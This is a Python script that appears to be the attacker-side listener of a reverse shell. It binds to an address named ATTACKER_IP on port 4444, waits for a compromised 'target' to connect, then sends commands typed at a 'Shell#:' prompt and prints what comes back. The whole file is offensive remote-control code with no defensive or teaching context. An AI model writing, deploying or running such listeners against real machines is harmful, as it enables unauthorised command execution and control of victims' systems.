import socket, json, base64, config

listener_ip = config.ATTACKER_IP

def server(ip, port):
    global target
    listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener.bind((ip, port))
    listener.listen(0)
    print('Listening...')
    target, address = listener.accept()
    print(f'Got connection from {address}')
    
def send(data):
    json_data = json.dumps(data)
    target.send(json_data.encode('utf-8'))
    
def receive():
    json_data = ''
    while True:
        try:
            json_data += target.recv(1024).decode('utf-8')
            return json.loads(json_data)
        except ValueError:
            continue
        
def run():
    while True:
        command = input('Shell#: ')
        send(command)
        result = receive().encode('utf-8')
        print(result.decode('utf-8'))
            
server(listener_ip, 4444)
run()